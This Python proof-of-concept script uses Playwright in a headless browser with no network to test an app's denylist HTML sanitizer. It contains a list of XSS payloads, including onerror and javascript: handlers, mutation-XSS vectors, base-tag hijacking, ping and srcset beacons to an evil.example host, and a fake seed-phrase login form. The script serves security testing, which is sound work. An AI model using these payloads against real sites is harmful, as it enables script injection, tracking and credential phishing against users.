import os
"""PoC W1: how robust is sanitize() in byte-app/ui/app.js (the denylist filter for fetched web pages)?
Headless Chromium, audio muted, no network: the function is cut out of app.js and run on payloads, the result is
put into a div like the app does (innerHTML) and we check whether script ran or dangerous things survived."""
import re, json, sys
from playwright.sync_api import sync_playwright
src = open(os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "byte-app", "ui", "app.js"), encoding="utf-8").read()
m = re.search(r"function sanitize\(.*?\n}\n", src, re.S)
fn = m.group(0)
payloads = {
 "plain onerror": '<img src=x onerror="window.__pwn=1">',
 "javascript: href": '<a href="javascript:window.__pwn=1">x</a>',
 "javascript: href mixed case/tab": '<a href="java\tscript:window.__pwn=1">x</a>',
 "a ping beacon": '<a href="https://example.org" ping="https://evil.example/track">x</a>',
 "picture/source srcset (tracking, bypasses 'text/read' image removal)": '<picture><source srcset="https://evil.example/t.png"><p>hi</p></picture>',
 "input/button kept (fake login UI)": '<input type=password placeholder="Enter your 12 words"><button>Unlock</button>',
 "mXSS math/mglyph/style": '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=window.__pwn=1&gt;">',
 "mXSS svg/desc/style": '<svg></p><style><a id="</style><img src=1 onerror=window.__pwn=1>">',
 "noscript mXSS": '<noscript><p title="</noscript><img src=x onerror=window.__pwn=1>">',
 "base tag": '<base href="https://evil.example/"><a href="/x">y</a>',
 "img src remote in 'full'": '<img src="https://evil.example/pixel.gif">',
 "details/ontoggle": '<details open ontoggle="window.__pwn=1">x</details>',
 "formaction on button": '<button formaction="javascript:window.__pwn=1">b</button>',
}
res = {}
with sync_playwright() as p:
    b = p.chromium.launch(args=["--mute-audio"])
    pg = b.new_page()
    pg.route("**/*", lambda r: r.abort())  # no network at all
    pg.set_content("<div id=t></div>")
    pg.evaluate("window.esc=(s)=>String(s??'').replace(/[&<>\"]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;','\"':'&quot;'}[c]))")
    pg.add_script_tag(content=fn)
    for name, pl in payloads.items():
        pg.evaluate("window.__pwn=0")
        out = pg.evaluate("([h,s])=>{const o=sanitize(h,s,'https://example.org/');document.getElementById('t').innerHTML=o;return o}", [pl, "read"])
        pg.wait_for_timeout(150)
        res[name] = {"script_ran": bool(pg.evaluate("window.__pwn")), "output": out[:200]}
    b.close()
for k, v in res.items():
    print(("SCRIPT RAN  " if v["script_ran"] else "no script   "), k, "=>", v["output"].replace("\n", " ")[:140])
